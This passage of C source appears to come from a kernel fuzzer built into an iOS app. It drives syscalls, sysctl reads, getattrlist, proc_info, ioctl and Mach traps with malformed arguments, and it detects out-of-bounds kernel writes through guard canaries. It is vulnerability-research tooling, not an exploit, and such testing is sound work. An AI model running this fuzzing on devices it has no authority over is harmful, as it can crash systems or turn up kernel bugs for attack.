    // local scalars; no user pointer or state-bearing input is supplied.
    uint64_t camera = 0;
    uint64_t mic = 0;
    uint64_t faceid = 0;

    int fd = open(receipt_path, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd >= 0) {
        const char pre[] =
            "PRE api=exclaves_indicator_min_on_time port=0 flags=0 "
            "outputs=local-u64x3 safety=read-only\n";
        kfz_receipt_write(fd, pre);
    }

    errno = 0;
    int32_t ret = api(0, 0, &camera, &mic, &faceid);
    int saved_errno = errno;

    if (fd >= 0) {
        char post[320];
        int n = snprintf(post, sizeof post,
                         "POST ret=%d errno=%d camera=0x%llx mic=0x%llx "
                         "faceid=0x%llx\n",
                         ret, saved_errno,
                         (unsigned long long)camera,
                         (unsigned long long)mic,
                         (unsigned long long)faceid);
        if (n > 0) kfz_receipt_write(fd, post);
        close(fd);
    }

    int n = snprintf(out, outlen,
                     "exclaves indicator API probe "
                     "ret=%d errno=%d camera=0x%llx mic=0x%llx "
                     "faceid=0x%llx receipt=%s\n",
                     ret, saved_errno,
                     (unsigned long long)camera,
                     (unsigned long long)mic,
                     (unsigned long long)faceid, receipt_path);
    return n < 0 ? -1 : n;
}

static int kfz_invoke(const kfz_call *c) {
    const uint64_t *a = (const uint64_t *)c->args;
    if (kfz_is_trap(c->number))
        return kfz_mach_trap((int)(c->number - KFZ_MACH_BASE), a);
    switch (c->narg) {
        case 0:  return g_sysc(kfz_call_number(c->number));
        case 1:  return g_sysc(kfz_call_number(c->number), a[0]);
        case 2:  return g_sysc(kfz_call_number(c->number), a[0], a[1]);
        case 3:  return g_sysc(kfz_call_number(c->number), a[0], a[1], a[2]);
        case 4:  return g_sysc(kfz_call_number(c->number), a[0], a[1], a[2], a[3]);
        case 5:  return g_sysc(kfz_call_number(c->number), a[0], a[1], a[2], a[3], a[4]);
        case 6:  return g_sysc(kfz_call_number(c->number), a[0], a[1], a[2], a[3], a[4], a[5]);
        case 7:  return g_sysc(kfz_call_number(c->number), a[0], a[1], a[2], a[3], a[4], a[5], a[6]);
        default: return g_sysc(kfz_call_number(c->number), a[0], a[1], a[2], a[3], a[4], a[5], a[6], a[7]);
    }
}

static void kfz_note_hit(uint64_t seq, const kfz_call *c, int hard,
                         uint32_t wrote_max, const char *what) {
    int fd = open(g_hitpath, O_WRONLY | O_CREAT | O_APPEND, 0644);
    if (fd < 0) return;
    char buf[640];
    int n = snprintf(buf, sizeof buf,
        "seq=%llu %s hard=%d phase=%u number=%u(%s) pattern=%u declared=%u wrote_max=%u "
        "narg=%u args=%llx,%llx,%llx,%llx,%llx,%llx,%llx,%llx\n",
        (unsigned long long)seq, what, hard, c->phase, c->number,
        (c->number < KFZ_MACH_BASE) ? kfz_sysent[c->number].name : "?",
        c->pattern, c->declared, wrote_max, c->narg,
        (unsigned long long)c->args[0], (unsigned long long)c->args[1],
        (unsigned long long)c->args[2], (unsigned long long)c->args[3],
        (unsigned long long)c->args[4], (unsigned long long)c->args[5],
        (unsigned long long)c->args[6], (unsigned long long)c->args[7]);
    if (n > 0) {
        ssize_t w = write(fd, buf, (size_t)n);
        (void)w;
        while (fsync(fd) != 0 && errno == EINTR) {}
    }
    close(fd);
}

static void kfz_tally(int ret, int faulted) {
    if (faulted) { g_err++; return; }   // counted in g_userfault already
    if (ret >= 0) { g_ok++; return; }
    switch (errno) {
        case EFAULT:  g_e_fault++; break;
        case EINVAL:  g_e_inval++; break;
        case ENOSYS:  g_e_nosys++; break;
        case EPERM:   g_e_perm++;  break;
        case EBADF:   g_e_badf++;  break;
        case EACCES:  g_e_acces++; break;
        default:      g_e_other++; break;
    }
    g_err++;
}

// Rebuild the structured input buffers for a generated call.  The campaign arms
// the canary buffers (wiping them to the fill pattern) immediately before each
// invoke, so anything the generators staged for the kernel has to be re-staged
// here at execute time.  Sweep/rand/one calls carry no structured input.
static const uint32_t kfz_sysctl_sizes[8] = { 0, 4, 8, 16, 0x40, 0x100, 0x1000, 0x2000 };

static void kfz_prefill(const kfz_call *c) {
    if (c->phase == PH_SYSCTL) {
        int i = (int)c->pattern;
        const int nleaf = 0x30, nsizes = 8, nops = 2;
        const int per = nleaf * nsizes * nops;
        int base = 1 + i / per;
        int j = i % per;
        int leaf = j % nleaf;
        int sz = (j / nleaf) % nsizes;
        uint8_t *mib = (uint8_t *)(uintptr_t)c->args[0];
        uint8_t *lenp = (uint8_t *)(uintptr_t)c->args[3];
        if (mib) {
            memset(mib, 0, 16);
            ((int32_t *)mib)[0] = base;
            ((int32_t *)mib)[1] = leaf;
        }
        if (lenp) {
            memset(lenp, 0, 16);
            *(uint32_t *)lenp = kfz_sysctl_sizes[sz];
        }
    } else if (c->phase == PH_ATTR) {
        int i = (int)c->pattern;
        const int nbit = 32, nsizes = 6, nopt = 2;
        const int per = nbit * nsizes * nopt;
        int j = i % per;
        int bit = j % nbit;
        uint8_t *al = (uint8_t *)(uintptr_t)c->args[1];
        if (al) {
            memset(al, 0, 32);
            al[0] = 5; al[1] = 0;                 // bitmapcount = 5
            uint32_t bm = (bit == 31) ? 0xffffffffu : (1u << bit);
            ((uint32_t *)al)[1] = bm;             // commonattr
            ((uint32_t *)al)[2] = (bit & 1) ? bm : 0;
            ((uint32_t *)al)[3] = (bit & 2) ? bm : 0;
            ((uint32_t *)al)[4] = (bit & 4) ? bm : 0;
            ((uint32_t *)al)[5] = (bit & 8) ? bm : 0;
        }
    }
}

// A guard trip can be our own construction.  We end-place a pointer and hand the
// kernel a small byte-size argument, but that size may bound a *different*
// argument (necp_match_policy's parameters_size bounds the input while the
// fixed-size output struct is the pointer we moved to the boundary), so a
// correct kernel spills into the guard.  Confirm by re-running with every
// pointer at offset 0 and every byte-size argument set to the full data length:
// a correct kernel then stays inside the region, so only a genuinely unbounded
// write still trips the guard.  Returns 1 if the trip is real (or the re-run
// faults us in userspace), 0 if it was an artifact.
static int kfz_confirm_oob(const kfz_call *c) {
    const kfz_sysent_t *e = kfz_sysent_of(c->number);
    int n = e->narg > 8 ? 8 : e->narg;
    kfz_call cc = *c;
    for (int i = 0; i < n; i++) {
        switch (e->k[i]) {
            case P_PTR:  cc.args[i] = (uint64_t)g_data[i & (KFZ_NBUF - 1)]; break;
            case P_SIZE: cc.args[i] = KFZ_DATA_LEN; break;
            case P_CNT:  cc.args[i] = 2; break;
            default: break;
        }
    }
    kfz_bufs_arm();
    kfz_prefill(&cc);
    int faulted = 0;
    if (sigsetjmp(g_jb, 1) == 0) {
        g_armed = 1;
        (void)kfz_invoke(&cc);
        g_armed = 0;
    } else {
        faulted = 1;
    }
    kfz_check_t ck2;
    kfz_bufs_check(&ck2);
    if (ck2.guard_mask) return 1;
    return faulted;
}

static void kfz_execute(uint64_t seq, const kfz_call *c) {
    g_cur_number = c->number;
    g_cur_phase = c->phase;
    g_cur_pattern = c->pattern;

    kfz_bufs_arm();
    kfz_prefill(c);        // rebuild structured inputs after the arm wiped them
    struct timespec t0, t1;
    clock_gettime(CLOCK_MONOTONIC, &t0);
    int ret;
    int faulted = 0;
    if (sigsetjmp(g_jb, 1) == 0) {
        g_armed = 1;
        ret = kfz_invoke(c);
        g_armed = 0;
    } else {
        // userspace fault inside the syscall — recoverable, and a signal in its
        // own right (the kernel touched our pointer without copyin/copyout).
        ret = -2;
        faulted = 1;
        g_userfault++;
        char what[40];
        snprintf(what, sizeof what, "USERFAULT/sig%u", (unsigned)g_fault_sig);
        kfz_note_hit(seq, c, 4, 0, what);
    }
    clock_gettime(CLOCK_MONOTONIC, &t1);
    long us = (long)((t1.tv_sec - t0.tv_sec) * 1000000 +
                     (t1.tv_nsec - t0.tv_nsec) / 1000);

    kfz_check_t ck;
    kfz_bufs_check(&ck);

    // Close a file descriptor we just created so the sweep cannot exhaust our
    // own descriptor table.  ret >= 3 keeps us clear of stdio.
    if ((kfz_sysent_of(c->number)->flags & KFZ_F_FDRET) && ret >= 3 && ret < (1 << 20))
        close(ret);

    g_calls++;
    kfz_tally(ret, faulted);

    // A call that took far longer than the backstop interval is either a
    // genuine slow path or a block the ITIMER broke; record it.
    if (us > 500000) g_watchdog_hits++;

    uint32_t wm_any = 0;
    for (int i = 0; i < KFZ_NBUF; i++)
        if (ck.wm[i] > wm_any) wm_any = ck.wm[i];

    if (ck.guard_mask) {
        // A head/tail guard moved: the kernel wrote outside the 8 KiB data
        // region it was handed.  Confirm it was not our own boundary
        // construction before counting it.
        if (kfz_confirm_oob(c)) {
            g_oob++;
            kfz_note_hit(seq, c, (int)ck.guard_mask, wm_any, "GUARD");
        } else {
            kfz_note_hit(seq, c, 0, wm_any, "GUARD-SOFT");
        }
    } else if ((c->phase == PH_SWEEP || c->phase == PH_IOCTL) && c->declared > 0) {
        // Start-placed boundary rung: the pointer sits at offset 0 and the
        // syscall was told the buffer is `declared` bytes.  If it wrote past
        // that, it ignored its own length argument (semantic oracle); the write
        // stays inside our mapping, so no guard trips.
        int q = kfz_first_ptr(kfz_sysent_of(c->number));
        int b = (q >= 0) ? (q & (KFZ_NBUF - 1)) : 0;
        if (q >= 0 && (uint64_t)c->args[q] == (uint64_t)g_data[b]
            && ck.wm[b] > c->declared) {
            g_weak++;
            kfz_note_hit(seq, c, 0, ck.wm[b], "OVER-DECLARED");
        }
    }
}

// ---------------------------------------------------------------------------
// generator
// ---------------------------------------------------------------------------
typedef struct {
    int      phase;
    int      pidx;
    int      phases[6];
    int      nphase;
    int      maxn;
    int      cur_number;
    int      cur_tpl;
    int      one_number;
    uint64_t rng;
    int      done;
} kfz_gen;

static void kfz_gen_init(kfz_gen *g, const char *mode, int maxn, uint64_t seed) {
    memset(g, 0, sizeof *g);
    g->maxn = maxn;
    g->rng = seed ? seed : kfz_now_seed();
    g_rng = g->rng;
    if (strncmp(mode, "one:", 4) == 0) {
        g->phases[0] = PH_ONE;
        g->nphase = 1;
        g->one_number = atoi(mode + 4);
    } else if (strncmp(mode, "tone:", 5) == 0) {
        // single mach trap, encoded like the sweep (KFZ_MACH_BASE + trap)
        g->phases[0] = PH_ONE;
        g->nphase = 1;
        g->one_number = KFZ_MACH_BASE + atoi(mode + 5);
    } else if (strcmp(mode, "sysctl") == 0) {
        g->phases[0] = PH_SYSCTL; g->nphase = 1;
    } else if (strcmp(mode, "attr") == 0) {
        g->phases[0] = PH_ATTR; g->nphase = 1;
    } else if (strcmp(mode, "proc") == 0) {
        g->phases[0] = PH_PROC; g->nphase = 1;
    } else if (strcmp(mode, "rand") == 0) {
        g->phases[0] = PH_RAND; g->nphase = 1;
    } else if (strcmp(mode, "mach") == 0) {
        g->phases[0] = PH_MACH; g->nphase = 1;
    } else if (strcmp(mode, "ioctl") == 0) {
        g->phases[0] = PH_IOCTL; g->nphase = 1;
    } else if (strcmp(mode, "all") == 0) {
        g->phases[0] = PH_SWEEP; g->phases[1] = PH_SYSCTL;
        g->phases[2] = PH_ATTR;  g->phases[3] = PH_PROC;
        g->phases[4] = PH_MACH;  g->phases[5] = PH_IOCTL;
        g->nphase = 6;
    } else {
        g->phases[0] = PH_SWEEP; g->nphase = 1;
    }
    g->phase = g->phases[0];
    g->cur_number = 0;
    g->cur_tpl = 0;
}

// sysctl MIB fuzz
static int kfz_gen_sysctl(int *cursor, kfz_call *c) {
    int i = *cursor;
    int nbase = 8, nleaf = 0x30, nsizes = 8;
    int per = nleaf * nsizes;
    if (i >= nbase * per) return 0;
    int j = i % per;
    int sz = (j / nleaf) % nsizes;
    static const uint32_t sizes[8] = { 0, 4, 8, 16, 0x40, 0x100, 0x1000, 0x2000 };
    c->number = 202;  // sysctl
    c->phase = PH_SYSCTL;
    c->pattern = (uint32_t)i;
    c->narg = 6;
    c->declared = sizes[sz];
    // Read-only.  A sysctl *write* mutates global kernel state, and a garbage
    // value written into e.g. kern.debug_syscall_rejection_mode arms a
    // persistent kill switch (EXC_GUARD/GUARD_TYPE_REJECTED_SC on the next
    // matching syscall).  Reads still drive the copyout bounds paths, which is
    // where the memory-safety bugs live.
    c->args[0] = (uint64_t)g_data[0];         // name (MIB)
    c->args[1] = 2;                           // namelen
    c->args[2] = (uint64_t)g_data[2];         // oldp
    c->args[3] = (uint64_t)g_data[1];         // oldlenp
    c->args[4] = 0;                           // newp
    c->args[5] = 0;                           // newlen
    (*cursor)++;
    return 1;
}

// getattrlist / fgetattrlist bitmap fuzz
static int kfz_gen_attr(int *cursor, kfz_call *c) {
    static const char *paths[4] = { "/", "/private", "/private/var", "/dev/null" };
    int i = *cursor;
    int nbit = 32, np = 4, nsizes = 6, nopt = 2;
    int per = nbit * nsizes * nopt;
    if (i >= np * per) return 0;
    int p = i / per;
    int j = i % per;
    int sz = (j / nbit) % nsizes;
    int opt = (j / (nbit * nsizes)) % nopt;
    static const uint32_t sizes[6] = { 0, 4, 0x40, 0x100, 0x1000, 0x2000 };
    c->number = (p == 3) ? 228 : 220;   // fgetattrlist for /dev/null, else getattrlist
    c->phase = PH_ATTR;
    c->pattern = (uint32_t)i;
    c->narg = 5;
    c->declared = sizes[sz];
    // The attribute-list contents are staged by kfz_prefill() at execute time.
    c->args[0] = (p == 3) ? (uint64_t)(fd_null >= 0 ? fd_null : fd_scratch)
                          : (uint64_t)paths[p];
    c->args[1] = (uint64_t)g_data[0];
    c->args[2] = (uint64_t)g_data[2];
    c->args[3] = sizes[sz];
    c->args[4] = (uint64_t)opt;
    (*cursor)++;
    return 1;
}

// proc_info callnum/flavor/pid/buffersize fuzz
static int kfz_gen_proc(int *cursor, kfz_call *c) {
    int i = *cursor;
    int ncall = 12, nflav = 20, nsz = 4;
    int per = nflav * nsz;
    if (i >= ncall * per) return 0;
    int callnum = 1 + i / per;
    int j = i % per;
    int flav = 1 + (j % nflav);
    // pid is pinned to self: probing pid 0 (kernel) with a region flavor makes
    // the kernel deliberately kill us (see kfz_sanitize).
    int pid = (int)getpid();
    static const uint32_t sizes[4] = { 0, 0x10, 0x100, 0x1000 };
    uint32_t sz = sizes[(j / nflav) % nsz];
    c->number = 336;   // proc_info
    c->phase = PH_PROC;
    c->pattern = (uint32_t)i;
    c->narg = 6;
    c->declared = sz;
    c->args[0] = (uint64_t)callnum;
    c->args[1] = (uint64_t)(uint32_t)pid;
    c->args[2] = (uint64_t)flav;
    c->args[3] = 0;
    c->args[4] = (uint64_t)g_data[0];
    c->args[5] = sz;
    (*cursor)++;
    return 1;
}

// ioctl(fd, request, arg) command-space sweep.  The request word is
// _IOC(dir,group,num,len): bits 30..31 direction, 16..29 length, 8..15 group,
// 0..7 number.  Two axes are covered per descriptor:
//   * every REAL command word decoded from the kernel headers (KFuzzIoctls.h)
//     -- these select live handlers; a synthetic number almost never does;
//     each is driven start-placed (weak rung: the handler wrote more than the
//     length it was handed) and end-placed at data_end - len (guard rung: a
//     copyout past the declared length lands in the tail canary);
//   * a synthetic _IOC(dir,size,group,num) grid, to catch handlers keyed on a
//     command the headers do not name.
// The fd itself is the sweep axis, so every descriptor gets the whole space.
#define KFZ_IO_SIZE_N 6
static int kfz_gen_ioctl(int *cursor, kfz_call *c) {
    if (g_niofd <= 0) return 0;
    static const uint32_t kSizes[KFZ_IO_SIZE_N] = { 0, 4, 8, 0x10, 0x100, 0x2000 };
    static const uint32_t kDirs[4]  = { 0u, 0x80000000u, 0x40000000u, 0xc0000000u };
    static const uint32_t kGroup[8] = { 0, 'i', 'f', 'r', 's', 't', 0x69, 0xff };
    static const uint32_t kNum[4]   = { 0, 1, 2, 0x7f };
    const int nreal = KFZ_NIOCTL;          // 2 templates each (weak + guard)
    const int nsyn  = 4 * KFZ_IO_SIZE_N * 8 * 4;
    const int per = nreal * 2 + nsyn;
    int i = *cursor;
    int fi = i / per;
    if (fi >= g_niofd) return 0;
    int j = i % per;
    uint32_t req, S;
    int endplace;
    if (j < nreal * 2) {
        int ci = j >> 1;
        endplace = j & 1;
        req = kfz_ioctls[ci].req;
        S = kfz_ioctls[ci].size;
    } else {
        int k = j - nreal * 2;
        int n = k % 4; k /= 4;
        int g = k % 8; k /= 8;
        int sz = k % KFZ_IO_SIZE_N; k /= KFZ_IO_SIZE_N;
        int d = k % 4;
        S = kSizes[sz];
        req = kDirs[d] | (S << 16) | (kGroup[g] << 8) | kNum[n];
        endplace = (k & 1);
    }
    // buffer index 2 == the pointer argument position, so the weak-rung check
    // in kfz_execute() sees args[2] == g_data[2] for the start-placed half.
    int b = 2;
    uint64_t off = 0;
    if (endplace && S > 0 && KFZ_DATA_LEN > S)
        off = (KFZ_DATA_LEN - S) & ~7ULL;      // end-place: guard rung
    c->number = 54;                            // ioctl
    c->phase = PH_IOCTL;
    c->pattern = (uint32_t)i;
    c->narg = 3;
    c->declared = S;
    c->args[0] = (uint64_t)(uint32_t)g_iofd[fi].fd;
    c->args[1] = (uint64_t)req;
    c->args[2] = (uint64_t)(g_data[b] + off);
    (*cursor)++;
    return 1;
}

static int kfz_gen_next(kfz_gen *g, kfz_call *c) {
    if (g->done) return 0;
    if (g->pidx >= g->nphase) { g->done = 1; return 0; }
    g->phase = g->phases[g->pidx];

    if (g->phase == PH_SWEEP) {
        while (g->cur_number <= g->maxn) {
            const kfz_sysent_t *e = &kfz_sysent[g->cur_number];
            if (g->cur_tpl == 0 && (e->flags & KFZ_F_SKIP)) {
                g->cur_number++; g->cur_tpl = 0; continue;
            }
            if (g->cur_tpl >= kfz_tpl_count(e)) {
                g->cur_number++; g->cur_tpl = 0; continue;
            }
            kfz_make(g->cur_number, g->cur_tpl, c);
            g->cur_tpl++;
            return 1;
        }
        g->pidx++; g->cur_number = 0; g->cur_tpl = 0;
        return kfz_gen_next(g, c);
    }
    if (g->phase == PH_ONE) {
        const kfz_sysent_t *e = kfz_sysent_of(
            (uint32_t)(g->one_number >= 0 &&
                       g->one_number < KFZ_MACH_BASE + KFZ_MAX_TRAP
                       ? g->one_number : 0));
        int n = e->narg > 8 ? 8 : e->narg;
        c->number = (uint32_t)g->one_number;
        c->phase = PH_ONE;
        c->pattern = (uint32_t)g->cur_tpl++;
        c->declared = 0;
        c->narg = (uint32_t)n;
        for (int i = 0; i < 8; i++) {
            c->args[i] = (i < n)
                ? kfz_atom(e->k[i], i, (unsigned)(kfz_rnd() % kfz_nkind(e->k[i])))
                : 0;
        }
        return 1;
    }
    if (g->phase == PH_MACH) {
        while (g->cur_number < KFZ_MAX_TRAP) {
            const kfz_sysent_t *e = &kfz_machtrap[g->cur_number];
            if (g->cur_tpl == 0 && (e->flags & KFZ_F_SKIP)) {
                g->cur_number++; g->cur_tpl = 0; continue;
            }
            if (g->cur_tpl >= kfz_tpl_count(e)) {
                g->cur_number++; g->cur_tpl = 0; continue;
            }
            kfz_make(KFZ_MACH_BASE + g->cur_number, g->cur_tpl, c);
            c->phase = PH_MACH;
            g->cur_tpl++;
            return 1;
        }
        g->pidx++; g->cur_number = 0; g->cur_tpl = 0;
        return kfz_gen_next(g, c);
    }
    if (g->phase == PH_RAND) {
        int num = (int)(kfz_rnd() % (unsigned)(g->maxn + 1));
        const kfz_sysent_t *e = &kfz_sysent[num];
        if (e->flags & KFZ_F_SKIP) { g->cur_tpl++; return kfz_gen_next(g, c); }
        int n = e->narg > 8 ? 8 : e->narg;
        c->number = (uint32_t)num;
        c->phase = PH_RAND;
        c->pattern = (uint32_t)g->cur_tpl++;
        c->declared = 0;
        c->narg = (uint32_t)n;
        for (int i = 0; i < 8; i++)
            c->args[i] = (i < n) ? kfz_atom(e->k[i], i, (unsigned)(kfz_rnd() % kfz_nkind(e->k[i]))) : 0;
        return 1;
    }
    if (g->phase == PH_SYSCTL) {
        if (kfz_gen_sysctl(&g->cur_tpl, c)) return 1;
        g->pidx++; g->cur_tpl = 0; return kfz_gen_next(g, c);
    }
    if (g->phase == PH_ATTR) {
        if (kfz_gen_attr(&g->cur_tpl, c)) return 1;
        g->pidx++; g->cur_tpl = 0; return kfz_gen_next(g, c);
    }
    if (g->phase == PH_PROC) {
        if (kfz_gen_proc(&g->cur_tpl, c)) return 1;
        g->pidx++; g->cur_tpl = 0; return kfz_gen_next(g, c);
    }
    if (g->phase == PH_IOCTL) {
        if (kfz_gen_ioctl(&g->cur_tpl, c)) return 1;
        g->pidx++; g->cur_tpl = 0; return kfz_gen_next(g, c);
    }
    g->done = 1;
    return 0;
}

// ---------------------------------------------------------------------------
// signal backstop
// ---------------------------------------------------------------------------
static void kfz_alarm(int sig) { (void)sig; }

// A syscall handed bad arguments can fault us in userspace (SIGSEGV/SIGBUS/...)
// before the kernel returns.  Those faults are recoverable, and they are
// themselves interesting — a syscall that dereferences a user pointer directly
// (rather than via copyin/copyout) is exactly the kind of bug we want.  Trap
// them, longjmp back to the fuzz loop, and record the fault.
static volatile uint64_t  g_fault_pc, g_fault_addr;

static const int kfz_fault_sigs[] = {
    SIGSEGV, SIGBUS, SIGILL, SIGABRT, SIGFPE, SIGTRAP, SIGSYS,
};
#define KFZ_NFAULTSIG (sizeof kfz_fault_sigs / sizeof kfz_fault_sigs[0])
static struct sigaction g_old_fault_sa[KFZ_NFAULTSIG];
static int g_traps_installed;

static void kfz_fault_handler(int sig, siginfo_t *si, void *uc) {
    if (!g_armed || !pthread_equal(pthread_self(), g_ftid)) {
        // Not ours: restore the default disposition and re-raise so a real
        // fault in another thread still crashes loudly.
        signal(sig, SIG_DFL);
        raise(sig);
        return;
    }
    g_armed = 0;
    g_fault_sig = sig;
    g_fault_addr = si ? (uint64_t)(uintptr_t)si->si_addr : 0;
    if (uc) {
        const ucontext_t *u = (const ucontext_t *)uc;
        g_fault_pc = (uint64_t)u->uc_mcontext->__ss.__pc;
    }
    siglongjmp(g_jb, 1);
}

static void kfz_install_traps(void) {
    struct sigaction sa;
    memset(&sa, 0, sizeof sa);
    sa.sa_sigaction = kfz_fault_handler;
    sa.sa_flags = SA_SIGINFO | SA_NODEFER;
    for (size_t i = 0; i < KFZ_NFAULTSIG; i++)
        sigaction(kfz_fault_sigs[i], &sa, &g_old_fault_sa[i]);
    g_traps_installed = 1;
}

static void kfz_remove_traps(void) {
    if (!g_traps_installed) return;
    for (size_t i = 0; i < KFZ_NFAULTSIG; i++)
        sigaction(kfz_fault_sigs[i], &g_old_fault_sa[i], NULL);
    g_traps_installed = 0;
}

// A blocking syscall (select/poll/read on a socket or pipe) can leave the
// campaign thread parked indefinitely.  setitimer(ITIMER_REAL) does not solve
// it: the resulting signal is process-directed, so the kernel is free to hand
// it to the main/SSH thread, and the blocked thread never sees EINTR.  Instead
// a small watchdog thread pokes the fuzzing thread *directly* with
// pthread_kill(); a thread-directed signal always interrupts that thread's
// syscall.  The no-op SIGALRM handler (installed by the campaign) keeps it
// from being fatal.
static void *kfz_watchdog(void *vp) {
    (void)vp;
    while (g_watch_live) {
        struct timespec ts = { 0, 250 * 1000 * 1000 };
        nanosleep(&ts, NULL);
        if (g_watch_live && g_armed) {
            g_watch_armed_seen = 1;
            g_watch_pokes++;
            pthread_kill(g_ftid, SIGALRM);
        }
    }
    return NULL;
}

static void kfz_watch_start(void) {
    g_watch_live = 1;
    g_watch_started = 0;
    if (pthread_create(&g_watch_thr, NULL, kfz_watchdog, NULL) == 0) {
        g_watch_started = 1;
        pthread_detach(g_watch_thr);
    } else {
        g_watch_live = 0;
    }
}

static void kfz_watch_stop(void) {
    g_watch_live = 0;
    g_armed = 0;             // no further pokes can be considered armed
    if (g_watch_started) {
        pthread_kill(g_watch_thr, SIGALRM);   // wake it out of nanosleep
        g_watch_started = 0;
    }
}

// ---------------------------------------------------------------------------
// campaign thread
// ---------------------------------------------------------------------------
typedef struct { char mode[32]; char jpath[512]; int maxn; long iters; uint64_t seed; } kfz_args;

static void *kfz_campaign(void *vp) {
    kfz_args *a = (kfz_args *)vp;
    char dir[600];
    snprintf(dir, sizeof dir, "%s", a->jpath);
    char *slash = strrchr(dir, '/');
    if (slash) *slash = 0; else snprintf(dir, sizeof dir, ".");

    if (kfz_journal_open(a->jpath) != 0) { g_running = 0; return NULL; }
    if (kfz_bufs_init() != 0) { g_running = 0; return NULL; }
    if (!g_sysc) g_sysc = (kfz_syscall_fn)dlsym(RTLD_DEFAULT, "syscall");
    if (!g_sysc) { g_running = 0; return NULL; }
    kfz_fds_init(dir);
    kfz_write_bases(a->jpath);
    kfz_ioctl_open_all();
    {   // descriptor map for the ioctl phase, so a hit can be named
        char fpath[600];
        snprintf(fpath, sizeof fpath, "%s.fds", a->jpath);
        int ff = open(fpath, O_WRONLY | O_CREAT | O_TRUNC, 0644);
        if (ff >= 0) {
            char line[96];
            for (int i = 0; i < g_niofd; i++) {
                int n = snprintf(line, sizeof line, "fd=%d %s\n",
                                 g_iofd[i].fd, g_iofd[i].name);
                if (n > 0) { ssize_t w = write(ff, line, (size_t)n); (void)w; }
            }
            close(ff);
        }
    }
    snprintf(g_hitpath, sizeof g_hitpath, "%s.hits", a->jpath);
    {   // each campaign starts a clean hit log
        int hf = open(g_hitpath, O_WRONLY | O_CREAT | O_TRUNC, 0644);
        if (hf >= 0) close(hf);
    }
    snprintf(g_mode, sizeof g_mode, "%s", a->mode);

    struct sigaction sa, old_sa;
    memset(&sa, 0, sizeof sa);
    sa.sa_handler = kfz_alarm;
    sa.sa_flags = 0;
    sigaction(SIGALRM, &sa, &old_sa);

    // A thread created from Swift may inherit a signal mask that blocks
    // SIGALRM; a blocked signal would leave a stalled syscall permanently
    // pending.  Force it unblocked on this thread.
    sigset_t alrm_set;
    sigemptyset(&alrm_set);
    sigaddset(&alrm_set, SIGALRM);
    pthread_sigmask(SIG_UNBLOCK, &alrm_set, NULL);

    g_ftid = pthread_self();
    kfz_install_traps();
    kfz_watch_start();

    kfz_gen g;
    kfz_gen_init(&g, a->mode, a->maxn, a->seed);
    g_rng = g.rng;

    g_budget_left = (a->iters > 0) ? a->iters : -1;   // <=0 means unlimited
    g_total_budget = a->iters;

    kfz_call batch[KFZ_BATCH];
    int done = 0;
    while (!done && !g_stop) {
        int nb = 0;
        for (; nb < KFZ_BATCH; nb++) {
            if (g_budget_left == 0) break;
            if (!kfz_gen_next(&g, &batch[nb])) { done = 1; break; }
            kfz_sanitize(&batch[nb]);
            if (g_budget_left > 0) g_budget_left--;
        }
        if (nb == 0) break;

        uint64_t seq0 = g_seq;
        for (int i = 0; i < nb; i++)
            kfz_journal_put(seq0 + i, &batch[i], 0);
        size_t off = (size_t)(seq0 % KFZ_NREC) * sizeof(kfz_rec);
        kfz_journal_commit(off, (size_t)nb * sizeof(kfz_rec));

        for (int i = 0; i < nb; i++) {
            if (g_stop) break;
            g_seq = seq0 + i;
            kfz_execute(seq0 + i, &batch[i]);
        }
        g_seq = seq0 + nb;
    }

    kfz_watch_stop();

    // SIGALRM's default action is to terminate the process, and the watchdog
    // pokes this thread every 250 ms.  A poke sent just before the campaign
    // ended can still be delivered *after* we restore the disposition here,
    // which killed the whole app at the end of every campaign (SpringBoard
    // logged "exited ... status: signal(2) code:SIGALRM(14)").  Never leave
    // SIGALRM armed to kill: restore the previous handler only if it was a real
    // handler, otherwise ignore it, so a late poke is discarded rather than
    // fatal.
    if (old_sa.sa_handler != SIG_DFL && old_sa.sa_handler != SIG_IGN) {
        sigaction(SIGALRM, &old_sa, NULL);
    } else {
        struct sigaction ign;
        memset(&ign, 0, sizeof ign);
        ign.sa_handler = SIG_IGN;
        sigaction(SIGALRM, &ign, NULL);
    }

    kfz_remove_traps();
    kfz_ioctl_close_all();
    g_running = 0;
    g_stop = 0;
    g_thread_live = 0;
    free(a);
    return NULL;
}

// ---------------------------------------------------------------------------
// public API
// ---------------------------------------------------------------------------
int spby_ksysfuzz_running(void) { return g_running; }

// Enumerate the descriptors the ioctl phase drives, without running a
// campaign.  Opens the candidate set, records names, closes.  Returns the
// count; fills out with one "fd=N name" line per descriptor.
int spby_kfuzz_fdprobe(char *out, size_t outlen) {
    int n = kfz_ioctl_open_all();
    size_t used = 0;
    if (out && outlen) {
        int m = snprintf(out, outlen, "ioctl descriptors: %d\n", n);
        if (m > 0) used = (size_t)m;
    }
    for (int i = 0; i < n && out && used + 1 < outlen; i++) {
        int m = snprintf(out + used, outlen - used, "  fd=%-3d %s\n",
                         g_iofd[i].fd, g_iofd[i].name);
        if (m <= 0) break;
        used += (size_t)m;
        if (used >= outlen) { used = outlen - 1; break; }
    }
    kfz_ioctl_close_all();
    return n;
}

// Our sysctl phase once wrote kern.debug_syscall_rejection_mode, which arms a
// global, reboot-persistent syscall-rejection guard: the next matching syscall
// (proc_info, among others) is "rejected" with EXC_GUARD/GUARD_TYPE_REJECTED_SC
// and the caller is killed.  Restore the default (ignore) before every campaign
// so a previous run's garbage value cannot keep killing us.
static void kfz_reset_kernel_kill_switch(void) {
    int zero = 0;
    (void)sysctlbyname("kern.debug_syscall_rejection_mode", NULL, NULL,
                       &zero, sizeof zero);
}

int spby_ksysfuzz_start(const char *journal_path, const char *mode,
                        int maxn, long iters, uint64_t seed) {
    kfz_reset_kernel_kill_switch();
    if (g_running) return -1;
    if (!journal_path || !mode) return -1;
    if (maxn <= 0 || maxn >= KFZ_MAX_SYSCALL) maxn = KFZ_MAX_SYSCALL - 1;
    if (!g_sysc) g_sysc = (kfz_syscall_fn)dlsym(RTLD_DEFAULT, "syscall");
    if (!g_sysc) return -1;

    kfz_args *a = (kfz_args *)calloc(1, sizeof *a);
    if (!a) return -1;
    snprintf(a->mode, sizeof a->mode, "%s", mode);
    snprintf(a->jpath, sizeof a->jpath, "%s", journal_path);
    a->maxn = maxn; a->iters = iters; a->seed = seed;

    // reset counters
    g_seq = g_calls = g_ok = g_oob = g_weak = g_err = 0;
    g_e_fault = g_e_inval = g_e_nosys = g_e_perm = g_e_badf = g_e_acces = g_e_other = 0;
    g_userfault = 0;
    g_watchdog_hits = 0;
    g_watch_pokes = 0;
    g_watch_armed_seen = 0;
    g_stop = 0;
    g_running = 1;
